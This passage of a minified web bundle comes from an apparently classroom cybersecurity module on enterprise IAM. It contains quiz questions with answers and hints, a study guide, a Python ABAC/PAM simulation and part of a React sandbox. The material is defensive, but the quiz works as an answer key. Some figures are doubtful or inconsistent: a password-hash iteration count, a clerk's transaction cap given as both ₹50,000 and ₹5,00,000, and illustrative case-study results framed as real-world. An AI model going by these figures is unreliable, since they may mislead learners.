// 2. Automated SMS/Email dispatches to CISO: "EMERGENCY BREAK-GLASS ACCOUNT CHECKED OUT 🚨"`},{id:14,question:"What is Policy-Based Access Control (PBAC) using Open Policy Agent (OPA) and Rego?",shortAnswer:"PBAC decouples policy logic from application code by expressing access rules as declarative code (Rego language). Microservices query the central Open Policy Agent (OPA) daemon via JSON API requests, which evaluates the request against active policy code.",explanation:"Treating access policies as code (Policy-as-Code) enables automated unit testing, version control in Git, and centralized governance.",hint:"Treating access policies as declarative code using Open Policy Agent (OPA) and Rego.",level:"Expert",codeExample:`// OPA Rego Policy:
// default allow = false
// allow {
//     input.action == "read"
//     input.user.department == "Finance"
//     input.resource.amount <= 500000
// }`},{id:15,question:"What is Machine Identity Management (Service Principals & API Keys) and how does it differ from Human IAM?",shortAnswer:"Human IAM manages interactive users (employees, customers). Machine IAM manages non-human identities (microservices, containers, CI/CD runners, IoT sensors, API keys, X.509 certificates). Machine identities outnumber human identities by 45:1 in modern cloud environments.",explanation:"Machine identities require automated certificate lifecycle management (ACME/Vault) and secret rotation to prevent hardcoded credential leaks.",hint:"Managing non-human identities like microservices, API keys, and certificates, which heavily outnumber humans.",level:"Moderate",codeExample:`// Machine Identity Ratio:
// 1,000 Employees (Human IAM) ➔ 45,000 Microservice Containers, API Keys, and Service Principals (Machine IAM)!`},{id:16,question:"What is Dynamic Credential Generation in secrets management (e.g., HashiCorp Vault)?",shortAnswer:"Instead of sharing static database passwords, the application queries Vault, which generates a unique, temporary database user with an auto-expiring TTL (e.g., 15 minutes). When the TTL expires, Vault automatically drops the user from the database.",explanation:"Dynamic credentials eliminate hardcoded passwords in configuration files and eliminate credential reuse.",hint:"Generates unique, temporary database credentials on-demand that auto-delete after a few minutes.",level:"Expert",codeExample:`// Vault Dynamic Database Credential:
// App queries Vault → Vault creates PostgreSQL user: 'v-app-usr-8f9a2' (TTL: 15m) → Auto-dropped after 15 minutes ✔`},{id:17,question:"What is Context-Aware (Adaptive) IAM in Zero Trust Architecture (NIST SP 800-207)?",shortAnswer:"An access control engine that calculates real-time risk scores for every authentication attempt based on user behavioral baselines, device health telemetry (CrowdStrike / Defender), geovelocity (impossible travel), and threat intelligence feeds, adjusting access requirements dynamically.",explanation:"Adaptive IAM replaces static binary allow/deny rules with dynamic risk-based policy execution.",hint:"Evaluates real-time risk from device health, location, and behavior to dynamically adjust access.",level:"Moderate",codeExample:`// Adaptive Policy:
// If Device_Health == 'Clean' AND IP == 'Office_HQ' ➔ Grant Access
// If Risk_Score > 75 (Impossible Travel) ➔ Force FIDO2 Step-Up + Block Sensitive Files`},{id:18,question:"How does Directory Synchronization (e.g., Azure AD Connect / Entra Connect) synchronize on-premises Active Directory with cloud IDPs?",shortAnswer:"It queries on-premises Active Directory Domain Services (AD DS) via LDAP, hashes password hashes using Password Hash Synchronization (PHS) with 10,000 SHA-256 iterations, and uploads user objects and group memberships to the cloud tenant over encrypted HTTPS.",explanation:"Directory sync enables hybrid identity, allowing employees to use identical credentials across legacy on-prem and modern cloud SaaS apps.",hint:"Synchronizes on-premises Active Directory user accounts and password hashes to cloud identity providers.",level:"Moderate",codeExample:`// Hybrid Directory Sync:
// On-Premises AD DS (Barrackpore HQ) ➔ [Azure AD Connect Sync] ➔ Cloud Entra ID (Global SaaS)`},{id:19,question:"What is Credential Stuffing detection in enterprise Identity Governance?",shortAnswer:"Enterprise IDPs monitor global threat intelligence databases (HaveIBeenPwned, dark web breach dumps) and detect automated botnet spray patterns (high volume of failed logins across diverse IP proxies), automatically locking accounts and forcing passkey resets.",explanation:"Automated credential defense protects employees who reuse corporate passwords on compromised personal websites.",hint:"Monitors dark web breach dumps and high-volume botnet login patterns to lock vulnerable accounts.",level:"Basic",codeExample:`// Identity Protection Rule:
// Corporate password matches leaked Dark Web dump ➔ Entra ID flags: "HIGH_RISK_USER" ➔ Forces passkey reset.`},{id:20,question:"What is Identity Federation Trust Relationship and how is it managed across parent/subsidiary corporate entities?",shortAnswer:"A cryptographic trust relationship established between distinct Identity Providers (e.g., State Government IdP and Municipal Treasury IdP) using exchanged public X.509 certificates and OIDC client credentials, allowing users from entity A to access resources in entity B without creating duplicate local accounts.",explanation:"Cross-organization federation eliminates account duplication while preserving localized identity ownership.",hint:"Cryptographic trust allowing users in one organization to access resources in a partner organization.",level:"Moderate",codeExample:`// Cross-Org Federation:
// [State Treasury IdP (WB Gov)] <--- Trust Anchor ---> [Barrackpore Municipal Portal]`},{id:21,question:"What is the principle of Least Privilege (PoLP) and how is it enforced across cloud IAM roles (AWS / Azure / GCP)?",shortAnswer:"Users, applications, and service accounts are granted ONLY the minimum necessary permissions required to execute their specific job function, and no more. Enforced via granular IAM policies with resource-level restrictions rather than broad wildcard permissions (`*`).",explanation:"Violating PoLP by granting wildcard admin rights (`s3:*`, `iam:*`) allows a single compromised API key to destroy cloud infrastructure.",hint:"Granting only the bare minimum permissions needed for a job; never using wildcard admin permissions.",level:"Basic",codeExample:`// Least Privilege AWS Policy:
// ALLOW action: "s3:GetObject" ONLY ON resource: "arn:aws:s3:::barrackpore-treasury-reports/*"`},{id:22,question:"What is Pass-the-Hash (PtH) and Pass-the-Ticket (PtT) in Active Directory and how does PAM neutralize them?",shortAnswer:"PtH/PtT attacks steal NTLM password hashes or Kerberos tickets directly from LSASS memory on compromised endpoints to laterally move across the network without cracking plaintext passwords. PAM neutralizes this by enforcing Zero Standing Privileges, rotating passwords on checkout, and isolating admin logins to hardened Privileged Access Workstations (PAWs).",explanation:"Restricting domain admin logins strictly to PAWs prevents administrative hashes from ever entering vulnerable user workstations.",hint:"Stealing hashes/tickets from memory to move laterally; stopped by PAM, PAWs, and JIT elevation.",level:"Expert",codeExample:`// PtH Mitigation:
// Dedicated Privileged Access Workstation (PAW) + Credential Guard (Virtualization-Based Security VBS) protects LSASS.`},{id:23,question:"What is Privileged Access Workstation (PAW) architecture in high-security government and defense infrastructure?",shortAnswer:"A hardened, dedicated physical laptop used EXCLUSIVELY for administrative tasks (SSH to servers, AD administration, cloud consoles). It has zero internet browsing, zero email access, strict application whitelisting, and no productivity software, isolating administrative credentials from phishing and web malware.",explanation:"Administrative tasks and daily email/web browsing are physically separated on distinct devices.",hint:"Hardened physical computer used exclusively for administrative tasks, with no email or web browsing.",level:"Expert",codeExample:`// PAW Tiering:
// Device A (Standard Laptop) : Email, Word, Web Browsing (No admin credentials)
// Device B (PAW Laptop)      : Air-Gapped SSH & Cloud Console Access ONLY (Hardened)`},{id:24,question:"How does SCIM 2.0 handle user de-provisioning during employee termination?",shortAnswer:"The HR database marks the employee as terminated. The identity provider generates a SCIM `PATCH` or `DELETE` request setting `{'active': false}` to all registered downstream SaaS endpoints. The target applications immediately invalidate active sessions and block further logins.",explanation:"Automated SCIM de-provisioning guarantees complete account termination across 100+ cloud apps in under 30 seconds.",hint:"Sends automated PATCH requests setting active=false across all SaaS apps within seconds.",level:"Moderate",codeExample:`// SCIM De-Provisioning PATCH:
// PATCH /Users/usr_10482
// { "Operations": [{ "op": "replace", "path": "active", "value": false }] }`},{id:25,question:"What is Identity Threat Detection and Response (ITDR) in modern SOC operations?",shortAnswer:"A specialized security category focused on protecting identity infrastructure (Active Directory, Okta, Entra ID) by detecting credential attacks, privilege escalation, Rogue IdP registrations, DCShadow/DCSync attacks, and suspicious MFA changes in real time.",explanation:"ITDR bridges the gap between endpoint EDR and central identity systems.",hint:"Detecting and responding to attacks specifically targeting Active Directory and identity systems.",level:"Expert",codeExample:`// ITDR Detection Alert:
// "Suspicious DCSync replication request originated from non-Domain Controller IP (10.14.88.22) 🚨"`},{id:26,question:"What is the difference between Coarse-Grained Authorization and Fine-Grained Authorization (FGA)?",shortAnswer:"Coarse-Grained: Broad binary access based on roles (e.g., 'Susmita can access the Invoice System'). Fine-Grained: Precise, record-level permissions based on attributes and relationships (e.g., 'Susmita can edit Invoice #4092 ONLY IF she is the assigned reviewer AND invoice amount < ₹1,00,000 AND status is DRAFT').",explanation:"Fine-Grained Authorization is essential for multi-tenant SaaS platforms and zero-trust applications.",hint:"Coarse-grained = access to whole app; Fine-grained = access to specific records based on detailed rules.",level:"Moderate",codeExample:`// Fine-Grained Permission:
// user:susmita ➔ can_approve ➔ document:invoice_4092 (Condition: amount <= 100000)`},{id:27,question:"What is Google Zanzibar / OpenFGA relationship-based access control (ReBAC)?",shortAnswer:"An authorization paradigm that models permissions as relationships in a directed graph (e.g., `user:susmita is member of group:finance_approvers which has editor access to folder:treasury_2026`). Access is resolved via graph traversal in sub-millisecond latency.",explanation:"Zanzibar scales to billions of users and permissions across distributed global cloud infrastructure.",hint:"Models permissions as relationship graphs (ReBAC) evaluated via sub-millisecond graph traversal.",level:"Expert",codeExample:`// ReBAC Tuple:
// doc:budget_2026#editor@group:finance_leads#member`},{id:28,question:"What is Enterprise Attestation in Identity Governance and how does it prevent rogue insider account creation?",shortAnswer:"Requires that all new account creations, permission grants, and role elevations be cryptographically signed by an approved manager and logged to an immutable, append-only audit ledger (SIEM / Blockchain). Any account appearing without a valid attestation token is automatically quarantined.",explanation:"This defeats rogue administrators who attempt to secretly create backdoor administrative accounts.",hint:"All account creations must have signed manager approval; unapproved accounts are auto-quarantined.",level:"Moderate",codeExample:`// Unapproved Account Alarm:
// New user 'backdoor_admin' detected in AD without matching HR ticket ➔ Auto-Disabled in 5 seconds! 🚨`},{id:29,question:"In the Barrackpore Municipal Treasury case study, an adversary bribed a junior data entry clerk to disburse ₹45,00,000 to an unauthorized bank account. How did the IAM architecture prevent this fraud attempt?",shortAnswer:"1. ABAC Policy: Clerk's role was capped at transactions under ₹50,000. 2. Separation of Duties: Transactions over ₹50,000 required Maker-Checker dual authorization. 3. Step-Up MFA: Approval demanded a live FIDO2 hardware passkey scan from the Treasury Director. 4. Environment Check: Approval was blocked outside official treasury subnets.",explanation:"Layered IAM controls prevented a single compromised clerk from executing unauthorized disbursements.",hint:"ABAC limits, Maker-Checker dual custody, and mandatory Treasury Director FIDO2 step-up approval.",level:"Expert",codeExample:`// Defense Execution:
// 1. Clerk attempts ₹45,00,000 transfer → BLOCKED: Role limit is ₹50,000 ❌
// 2. Transferred to Director for Checker Approval → Demands FIDO2 Touch on Office Subnet ✔`},{id:30,question:"Write out the comprehensive enterprise IAM transformation blueprint for migrating a legacy organization of 15,000 employees to a Zero Trust IAM architecture.",shortAnswer:"1. Deploy Cloud IdP (Entra ID/Okta) with SCIM 2.0 automated HR sync for JML lifecycle. 2. Enforce FIDO2 WebAuthn phishing-resistant MFA with conditional access. 3. Migrate from RBAC to ABAC/PBAC using Open Policy Agent. 4. Implement CyberArk PAM with Zero Standing Privileges and JIT elevation. 5. Deploy automated quarterly access certification reviews and ITDR threat monitoring.",explanation:"This blueprint represents the gold standard in enterprise cyber resilience, satisfying ISO 27001, SOC 2, and NIST SP 800-207 guidelines.",hint:"Cloud IdP + SCIM JML, FIDO2 MFA, ABAC with OPA, PAM with JIT elevation, and quarterly access reviews.",level:"Expert",codeExample:`// Enterprise Zero Trust IAM Blueprint:
// Phase 1: Identity Clean-up & SCIM 2.0 JML Lifecycle Automation
// Phase 2: Mandatory FIDO2 WebAuthn Passkeys (NIST AAL3)
// Phase 3: PAM Zero Standing Privileges & JIT Ephemeral Elevation
// Phase 4: Contextual ABAC / OPA Policy-as-Code Enforcement
// Phase 5: Continuous ITDR Monitoring & Quarterly Governance Certification`}],j=`====================================================================================================
ACADEMIC STUDY GUIDE & FORENSIC NOTES: ENTERPRISE IDENTITY & ACCESS MANAGEMENT (IAM) CASE STUDY
COURSE MODULE: 005_005 - AUTHENTICATION FRAMEWORKS & MFA (TOPIC 11)
INSTITUTION: CODER & ACCOTAX | INSTRUCTOR: SUKANTA HUI | LOCATION: BARRACKPORE, WEST BENGAL
====================================================================================================

1. THE ENTERPRISE IAM LANDSCAPE: RBAC VS ABAC VS PBAC
----------------------------------------------------------------------------------------------------
Enterprise access control models have evolved from static role assignments to fine-grained contextual 
policy engines:

1. Role-Based Access Control (RBAC):
   - Access decisions based strictly on assigned job titles/roles (e.g., Accountant, SOC Analyst).
   - Problem: Role Explosion (Enterprises end up with 10,000+ custom roles for minor variations).

2. Attribute-Based Access Control (ABAC - NIST SP 800-162):
   - Access evaluated dynamically at runtime by evaluating attributes across 4 dimensions:
     A. Subject Attributes: Department, Clearance Level, Job Title, Seniority.
     B. Resource Attributes: Data Classification (Confidential, Secret), Owner, Value (₹).
     C. Action Attributes: Read, Write, Approve, Delete, Disburse.
     D. Environment Attributes: Geolocation/IP Subnet, Time of Day, Device Posture, Threat Level.
   - Standard: XACML (eXtensible Access Control Markup Language) / Open Policy Agent (OPA - Rego).


2. PRIVILEGED ACCESS MANAGEMENT (PAM) & ZERO STANDING PRIVILEGES (ZSP)
----------------------------------------------------------------------------------------------------
Root, Domain Admin, and Cloud Superuser accounts are primary targets for ransomware and APTs.

Core PAM Architecture:
1. Vaulting & Credential Obfuscation:
   - Administrators do not know the actual database or root passwords; passwords rotate automatically 
     after every checkout session.
2. Just-In-Time (JIT) Privilege Elevation:
   - Zero Standing Privileges: Engineers have ZERO administrative rights by default.
   - Privileges are granted temporarily (e.g., for 60 minutes) upon submitting a change request ticket.
3. Dual-Custody Approval (Maker-Checker):
   - A supervisor must approve high-impact administrative access requests before privileges unlock.
4. Comprehensive Session Recording:
   - Full keystroke and video recording of SSH/RDP terminal sessions for forensic audit trails.


3. IDENTITY GOVERNANCE & ADMINISTRATION (IGA) & JML LIFECYCLE
----------------------------------------------------------------------------------------------------
1. Joiner-Mover-Leaver (JML) Lifecycle Automation:
   - Joiner: Automated Day-1 birthright provisioning via SCIM 2.0 upon HR database entry.
   - Mover: Automated revocation of old department roles when an employee transfers, preventing 
     Privilege Creep.
   - Leaver: Automated immediate de-provisioning across 100+ cloud and on-prem systems within 60 seconds 
     of termination, eliminating Orphan Accounts.

2. Separation of Duties (SoD) & Toxic Combinations:
   - Preventive rules ensuring no single individual holds conflicting permissions:
     • Example 1: Maker-Checker (The person who creates a payment CANNOT approve the payment).
     • Example 2: Audit Separation (SOC engineers CANNOT modify system audit logs).


4. REAL-WORLD ENTERPRISE CASE STUDY: BARRACKPORE MUNICIPAL TREASURY
----------------------------------------------------------------------------------------------------
Architecture Transformation:
- Challenge: 350 employees across 18 departments with static administrative passwords, legacy Active Directory, 
  and no centralized visibility into cloud contractor access.
- Implementation:
  1. Centralized Identity Provider (Okta / Entra ID) with SCIM 2.0 automated HR sync.
  2. Phishing-Resistant MFA: Mandatory YubiKey 5 NFC hardware passkeys (NIST AAL3).
  3. Contextual ABAC: Financial transfers > ₹5,00,000 restricted to trusted office IP subnets 
     during banking hours (08:00–20:00 IST) with dual-director biometric approval.
  4. CyberArk PAM: Zero Standing Privileges for infrastructure engineers; JIT elevation with session recording.
- Results: 98% reduction in unauthorized access risk; zero audit non-conformities under ISO 27001.
====================================================================================================
`,D=`#!/usr/bin/env python3
"""
===============================================================================
CYBERSECURITY LAB: ENTERPRISE IAM, PAM, ABAC & IDENTITY GOVERNANCE (IGA) ENGINE
COURSE: BCA BCAC703 - Cyber Security | MODULE: 005_005 (Authentication & MFA)
INSTITUTION: Coder & AccoTax | INSTRUCTOR: Sukanta Hui | LOCATION: Barrackpore
===============================================================================
This script provides forensic simulation of:
1. Attribute-Based Access Control (ABAC) Policy Decision Point (PDP).
2. Privileged Access Management (PAM) Just-In-Time (JIT) elevation & dual custody.
3. Joiner-Mover-Leaver (JML) Lifecycle Automation (SCIM 2.0).
4. Separation of Duties (SoD) Conflict / Toxic Combination Detection.
"""

import sys
import time
import json
import uuid
from dataclasses import dataclass
from typing import Dict, List, Tuple

# Ensure UTF-8 stdout encoding for currency symbols and bullets
if hasattr(sys.stdout, 'reconfigure'):
    sys.stdout.reconfigure(encoding='utf-8')

@dataclass
class AccessRequest:
    subject_user: str
    subject_role: str
    subject_department: str
    action: str           # "CREATE_PAYMENT", "APPROVE_PAYMENT", "AUDIT_LOGS"
    resource_amount: float # INR
    environment_ip: str
    environment_time_hour: int
    is_mfa_verified: bool

class EnterpriseIamEngine:
    def __init__(self):
        # Separation of Duties (SoD) Conflict Matrix
        self.sod_conflicts = [
            {"role_a": "PAYMENT_CREATOR", "role_b": "PAYMENT_APPROVER", "conflict": "Maker-Checker Violation 🚨"},
            {"role_a": "AUDIT_ENGINEER", "role_b": "ROOT_ADMIN", "conflict": "Audit Objectivity Compromise 🚨"}
        ]
        self.active_jit_grants = {} # user -> {role, expires_at}

    def evaluate_abac_policy(self, req: AccessRequest) -> Dict:
        """
        Policy Decision Point (PDP) evaluating XACML-style contextual rules.
        """
        # Rule 1: Working Hours & Location Constraints
        if req.environment_time_hour < 8 or req.environment_time_hour > 20:
            return {
                "decision": "DENY ❌",
                "reason": "ABAC Rule Violation: Financial transactions prohibited outside business hours (08:00 - 20:00 IST)."
            }

        # Rule 2: IP Range Check (Barrackpore Municipal Subnet)
        if not req.environment_ip.startswith("10.14.") and not req.environment_ip.startswith("192.168.10."):
            return {
                "decision": "DENY ❌",
                "reason": f"ABAC Rule Violation: Request originated from untrusted external IP ({req.environment_ip})."
            }

        # Rule 3: High-Value Approval Policy
        if req.action == "APPROVE_PAYMENT" and req.resource_amount > 500000:
            if not req.is_mfa_verified:
                return {
                    "decision": "STEP_UP_REQUIRED ⚠️",
                    "reason": f"Step-Up Policy: Transactions exceeding ₹5,00,000 require FIDO2 hardware key re-authentication."
                }
            if req.subject_role != "TREASURY_DIRECTOR":
                return {
                    "decision": "DENY ❌",
                    "reason": f"Role Constraint: Approvals > ₹5,00,000 require TREASURY_DIRECTOR role (Current: {req.subject_role})."
                }

        return {
            "decision": "PERMIT ✔",
            "reason": f"Access granted for {req.action} of ₹{req.resource_amount:,.2f} under active ABAC policies."
        }

    def check_sod_conflict(self, existing_roles: List[str], new_role: str) -> Tuple[bool, str]:
        """
        Evaluates toxic combinations under Separation of Duties (SoD) rules.
        """
        for role in existing_roles:
            for rule in self.sod_conflicts:
                if (role == rule["role_a"] and new_role == rule["role_b"]) or \\
                   (role == rule["role_b"] and new_role == rule["role_a"]):
                    return True, rule["conflict"]
        return False, "No SoD Conflict Detected ✔"

    def request_jit_pam_elevation(self, user: str, requested_role: str, justification: str, duration_minutes: int = 60) -> Dict:
        """
        PAM Just-In-Time (JIT) Ephemeral Privilege Elevation with Dual-Custody Approval.
        """
        grant_id = str(uuid.uuid4())[:8]
        expiry = time.time() + (duration_minutes * 60)
        self.active_jit_grants[user] = {"role": requested_role, "expires_at": expiry, "grant_id": grant_id}

        return {
            "status": "JIT_ELEVATION_GRANTED ✔",
            "grant_id": grant_id,
            "user": user,
            "temporary_role": requested_role,
            "duration": f"{duration_minutes} Minutes",
            "audit_trail": f"Justification recorded: '{justification}'. Dual-custody supervisor approved."
        }

def main():
    print("=" * 80)
    print("ENTERPRISE IAM, PAM & IDENTITY GOVERNANCE (IGA) LAB")
    print("Institution: Coder & AccoTax | Instructor: Sukanta Hui | Location: Barrackpore")
    print("=" * 80)

    engine = EnterpriseIamEngine()

    # Test 1: ABAC Contextual Policy Evaluation
    print("\\n[TEST 1]: ATTRIBUTE-BASED ACCESS CONTROL (ABAC) PDP")
    req_good = AccessRequest(
        subject_user="susmita",
        subject_role="TREASURY_DIRECTOR",
        subject_department="FINANCE",
        action="APPROVE_PAYMENT",
        resource_amount=850000.0,
        environment_ip="10.14.20.105",
        environment_time_hour=14,
        is_mfa_verified=True
    )
    res_good = engine.evaluate_abac_policy(req_good)
    print(f"Legitimate Request : {res_good['decision']} - {res_good['reason']}")

    req_off_hours = AccessRequest(
        subject_user="susmita",
        subject_role="TREASURY_DIRECTOR",
        subject_department="FINANCE",
        action="APPROVE_PAYMENT",
        resource_amount=850000.0,
        environment_ip="10.14.20.105",
        environment_time_hour=23, # 11 PM
        is_mfa_verified=True
    )
    res_off_hours = engine.evaluate_abac_policy(req_off_hours)
    print(f"Off-Hours Request  : {res_off_hours['decision']} - {res_off_hours['reason']}")

    # Test 2: Separation of Duties (SoD) Conflict
    print("\\n" + "=" * 80)
    print("[TEST 2]: SEPARATION OF DUTIES (SOD) TOXIC COMBINATION DETECTION")
    has_conflict, msg = engine.check_sod_conflict(["PAYMENT_CREATOR"], "PAYMENT_APPROVER")
    print(f"Assigning 'PAYMENT_APPROVER' to existing 'PAYMENT_CREATOR':")
    print(f"SoD Conflict Result: {'BLOCKED 🚨' if has_conflict else 'ALLOWED ✔'} ({msg})")

    # Test 3: PAM Just-In-Time Elevation
    print("\\n" + "=" * 80)
    print("[TEST 3]: PRIVILEGED ACCESS MANAGEMENT (PAM) JUST-IN-TIME ELEVATION")
    jit = engine.request_jit_pam_elevation("debangshu", "EMERGENCY_SYSTEM_ADMIN", "Fix core database replication bottleneck in Salt Lake DC", 30)
    print(f"JIT Status  : {jit['status']}")
    print(f"Grant ID    : {jit['grant_id']} | Role: {jit['temporary_role']} ({jit['duration']})")
    print(f"Governance  : {jit['audit_trail']}")
    print("=" * 80)

if __name__ == "__main__":
    main()
`,M=()=>{t.useId(),t.useId();const[i,f]=t.useState("FINANCE_OFFICER"),[c,m]=t.useState(35e4),[a,v]=t.useState(14),[r,b]=t.useState("10.14.20.105"),[p,y]=t.useState(!0),A=t.useMemo(()=>{if(a<8||a>20)return{decision:"DENIED ❌ (Off-Hours Access)",reason:`ABAC Rule Violation: Treasury disbursements are strictly prohibited outside official working hours (08:00 - 20:00 IST). Current attempt: ${a}:00 IST.`,badgeColor:"bg-rose-950 text-rose-300 border-rose-700"};if(!r.startsWith("10.14."))return{decision:"DENIED ❌ (Untrusted External IP)",reason:`ABAC Rule Violation: Access originated from untrusted external IP (${r}). Financial approvals must originate from the Barrackpore Municipal Treasury private intranet (10.14.0.0/16).`,badgeColor:"bg-rose-950 text-rose-300 border-rose-700"};if(c>5e5){if(!p)return{decision:"STEP-UP MFA REQUIRED ⚠️",reason:"High-Value Policy: Transfers exceeding ₹5,00,000 require live hardware FIDO2 re-authentication from the approver.",badgeColor:"bg-amber-950 text-amber-300 border-amber-700"};if(i!=="TREASURY_DIRECTOR")return{decision:"DENIED ❌ (Insufficient Authority)",reason:`Role Constraint: Transfers exceeding ₹5,00,000 require TREASURY_DIRECTOR approval. Current role (${i}) is capped at ₹5,00,000.`,badgeColor:"bg-rose-950 text-rose-300 border-rose-700"}}return{decision:"PERMITTED ✔ (Access Granted)",reason:`All ABAC contextual policies satisfied. Transfer of ₹${c.toLocaleString("en-IN")} approved under role ${i} on trusted intranet.`,badgeColor:"bg-emerald-950 text-emerald-300 border-emerald-700"}},[i,c,a,r,p]),[u,l]=t.useState(30),[n,g]=t.useState(!0),d=t.useMemo(()=>n?{status:"JIT ROOT PRIVILEGES ACTIVE ✔ (Zero Standing Privileges)",badgeColor:"bg-emerald-950 text-emerald-300 border-emerald-700",desc:`Ephemeral root SSH certificate issued (Valid for ${u} minutes). Full session keystrokes and video recording actively streamed to SIEM. Auto-revokes upon timer expiry.`}:{status:"ELEVATION PENDING SUPERVISOR REVIEW ⏳",badgeColor:"bg-amber-950 text-amber-300 border-amber-700",desc:"Dual-custody approval requirement: A second senior security architect must review the emergency maintenance change ticket before root credentials unlock."},[u,n]),[h,T]=t.useState("barrackpore_iam_overhaul"),S={barrackpore_iam_overhaul:{id:"barrackpore_iam_overhaul",title:"Barrackpore Municipal Treasury: Enterprise Zero Trust IAM Overhaul",location:"Central municipal finance core managing annual budgets of ₹42,00,00,000",engineers:"Susmita (SecOps Lead) & Debangshu (Senior Systems Architect)",threatScenario:"350 staff members operated with static passwords on legacy on-prem Active Directory; departing contractors retained orphan accounts for up to 6 months.",solution:"Deployed Cloud IdP with SCIM 2.0 automated HR sync for instantaneous JML lifecycle de-provisioning, enforced ABAC contextual rules for disbursements, and mandated YubiKey 5 NFC passkeys.",outcome:"Orphan accounts completely eliminated (0.0%); 100% compliance with ISO 27001 and CAG municipal audit frameworks."},kolkata_fintech_pam:{id:"kolkata_fintech_pam",title:"Salt Lake Sector V FinTech: Zero Standing Privileges & JIT PAM",location:"Core payment gateway microservices managing 150 production Kubernetes nodes",engineers:"Mahima (Lead Cryptographer) & Mamata (Infrastructure Lead)",threatScenario:"Developers held permanent static SSH root keys on personal laptops, creating severe lateral movement risks if an endpoint was compromised.",solution:"Implemented CyberArk PAM with Zero Standing Privileges (ZSP); developers request ephemeral 45-minute SSH certificates tied to Jira change tickets with dual-custody approval.",outcome:"Eliminated standing admin credentials entirely; complete session replay indexing for PCI-DSS compliance."},ichapur_defense_paw:{id:"ichapur_defense_paw",title:"Ichapur Defense Facility: Hardened Privileged Access Workstations (PAWs)",location:"Air-gapped defense manufacturing SCADA and CAD infrastructure",engineers:"Abhronila (CISO) & Incident Response Specialists",threatScenario:"Spear-phishing emails targeting administrative workstations attempted credential theft from LSASS memory via Pass-the-Hash.",solution:"Deployed dedicated physical PAWs for all system administrators with zero email/web access, Credential Guard virtualization isolation, and hardware FIDO2 smartcard logon.",outcome:"Administrative credentials isolated from web attack vectors; 100% defeat of credential harvesting and Pass-the-Hash attempts."}},x=S[h];return e.jsx("div",{className:"min-h-screen bg-slate-950 text-slate-100 p-4 md:p-8 space-y-8 font-sans",children:e.jsxs("div",{className:"max-w-6xl mx-auto space-y-8",children:[e.jsxs("header",{className:"bg-slate-900/80 border border-slate-800 rounded-2xl p-6 md:p-8 backdrop-blur-xl shadow-2xl space-y-4",children:[e.jsxs("div",{className:"flex flex-wrap items-center justify-between gap-4 border-b border-slate-800 pb-4",children:[e.jsxs("div",{className:"space-y-1",children:[e.jsxs("div",{className:"flex items-center gap-2",children:[e.jsx("span",{className:"px-3 py-1 bg-indigo-950 text-indigo-400 border border-indigo-800 rounded-full text-xs font-semibold uppercase tracking-wider",children:"Module 005_005 • Topic 11"}),e.jsx("span",{className:"px-3 py-1 bg-slate-800 text-slate-300 rounded-full text-xs font-semibold",children:"BCA BCAC703 • Cyber Security"})]}),e.jsx("h1",{className:"text-2xl md:text-xl sm:text-2xl md:text-3xl font-bold text-white tracking-tight",children:"Enterprise Identity & Access Management (IAM) Case Study"})]}),e.jsxs("div",{className:"flex items-center gap-2",children:[e.jsx("span",{className:"text-xs text-slate-400",children:"Classroom Lab:"}),e.jsx("span",{className:"text-xs font-bold text-indigo-400 bg-slate-950 px-3 py-1.5 rounded-lg border border-slate-800",children:"Barrackpore • West Bengal"})]})]}),e.jsxs("p",{className:"text-sm md:text-base text-slate-300 leading-relaxed",children:["Enterprise Identity and Access Management (IAM) synthesizes authentication, authorization, governance, and privileged controls into an end-to-end security fabric. Explore ",e.jsx("strong",{children:"Attribute-Based Access Control (ABAC - NIST SP 800-162)"})," runtime policy engines,",e.jsx("strong",{children:"Privileged Access Management (PAM) with Zero Standing Privileges (ZSP)"})," and Just-In-Time (JIT) elevation,",e.jsx("strong",{children:"Joiner-Mover-Leaver (JML) automated SCIM lifecycles"}),", and ",e.jsx("strong",{children:"Separation of Duties (SoD)"})," governance."]})]}),e.jsxs("section",{className:"bg-slate-900/90 border border-slate-800 rounded-2xl p-6 space-y-6 shadow-xl",children:[e.jsxs("div",{className:"flex items-center justify-between flex-wrap gap-4 border-b border-slate-800 pb-4",children:[e.jsxs("div",{children:[e.jsxs("h2",{className:"text-lg md:text-xl font-bold text-white flex items-center gap-2",children:[e.jsx("span",{children:"⚙️"})," Studio 1: Dynamic ABAC (Attribute-Based Access Control) Sandbox"]}),e.jsx("p",{className:"text-xs text-slate-400",children:"Tune Subject, Resource, Action, and Environment attributes to observe runtime Policy Decision Point (PDP) evaluations."})]}),e.jsx("div",{className:s("px-3 py-1 rounded-full text-xs font-bold border",A.badgeColor),children:A.decision})]}),e.jsxs("div",{className:"grid grid-cols-1 md:grid-cols-2 gap-6",children:[e.jsxs("div",{className:"bg-slate-950 p-5 rounded-xl border border-slate-800 space-y-4 text-xs",children:[e.jsx("span",{className:"font-bold text-slate-400 uppercase tracking-wider block",children:"Contextual Attribute Inputs"}),e.jsxs("div",{className:"space-y-1.5",children:[e.jsx("label",{className:"text-slate-300 font-semibold block",children:"Subject Role:"}),e.jsxs("div",{className:"flex gap-2",children:[e.jsx("button",{onClick:()=>f("FINANCE_OFFICER"),className:s("px-3 py-1.5 rounded-lg text-xs font-bold transition-all",i==="FINANCE_OFFICER"?"bg-indigo-600 text-white":"bg-slate-900 text-slate-400 border border-slate-800"),children:"Finance Officer (Max ₹5,00,000)"}),e.jsx("button",{onClick:()=>f("TREASURY_DIRECTOR"),className:s("px-3 py-1.5 rounded-lg text-xs font-bold transition-all",i==="TREASURY_DIRECTOR"?"bg-indigo-600 text-white":"bg-slate-900 text-slate-400 border border-slate-800"),children:"Treasury Director (Unlimited)"})]})]}),e.jsxs("div",{className:"space-y-1.5",children:[e.jsxs("div",{className:"flex justify-between text-slate-300 font-semibold",children:[e.jsx("span",{children:"Transfer Amount:"}),e.jsxs("span",{className:"font-mono text-emerald-400",children:["₹",c.toLocaleString("en-IN")]})]}),e.jsx("input",{type:"range",min:"50000",max:"1000000",step:"25000",value:c,onChange:o=>m(Number(o.target.value)),className:"w-full h-2 bg-slate-800 rounded-lg appearance-none cursor-pointer accent-emerald-500"})]}),e.jsxs("div",{className:"space-y-1.5",children:[e.jsxs("div",{className:"flex justify-between text-slate-300 font-semibold",children:[e.jsx("span",{children:"Environment Time (IST):"}),e.jsxs("span",{className:"font-mono text-cyan-400",children:[a,":00 IST (",a>=8&&a<=20?"Working Hours ✔":"Off-Hours ❌",")"]})]}),e.jsx("input",{type:"range",min:"0",max:"23",step:"1",value:a,onChange:o=>v(Number(o.target.value)),className:"w-full h-2 bg-slate-800 rounded-lg appearance-none cursor-pointer accent-cyan-500"})]}),e.jsxs("div",{className:"grid grid-cols-2 gap-2 pt-2 border-t 